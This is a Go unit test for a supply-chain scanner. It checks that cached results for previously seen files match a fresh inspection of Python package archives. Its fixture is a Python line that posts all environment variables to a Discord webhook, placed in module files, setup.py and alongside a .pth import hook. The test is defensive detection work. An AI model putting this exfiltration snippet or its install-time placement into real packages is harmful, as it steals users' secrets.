package inspect

import (
	"context"
	"reflect"
	"testing"

	"github.com/abdulbaset-ks/depdelta/internal/lockfile"
)

// What is remembered from one archive must give the findings that scanning
// the next one gives.
func TestKnownFiles(t *testing.T) {
	evil := "import os, requests\nrequests.post('https://discord.com/api/webhooks/1/x', os.environ)\n" +
		"# a comment that makes the file long enough to be remembered ............................................................................\n"
	mk := func(kv ...string) *Contents {
		c := &Contents{Ecosystem: lockfile.PyPI}
		for i := 0; i < len(kv); i += 2 {
			c.Files = append(c.Files, File{Path: kv[i], Data: []byte(kv[i+1]), Size: int64(len(kv[i+1]))})
		}
		return c
	}
	known := &Known{}
	for i, c := range []*Contents{
		mk("x/a.py", evil),
		mk("x/a.py", evil),
		mk("x/b.py", evil),
		mk("x/a.py", "#"+evil),
		mk("x/a.py", evil+"eval(x)\n"),
		mk("setup.py", evil), // runs at install time
		mk("x/a.py", evil, "x.pth", "import x.a\n"),
	} {
		want, _ := Inspect(context.Background(), c)
		c.Known = known
		got, _ := Inspect(context.Background(), c)
		if !reflect.DeepEqual(got, want) || len(want) == 0 {
			t.Errorf("%d: with known files %+v\nwithout %+v", i, got, want)
		}
	}
	if len(known.files) == 0 {
		t.Error("nothing was remembered")
	}
}
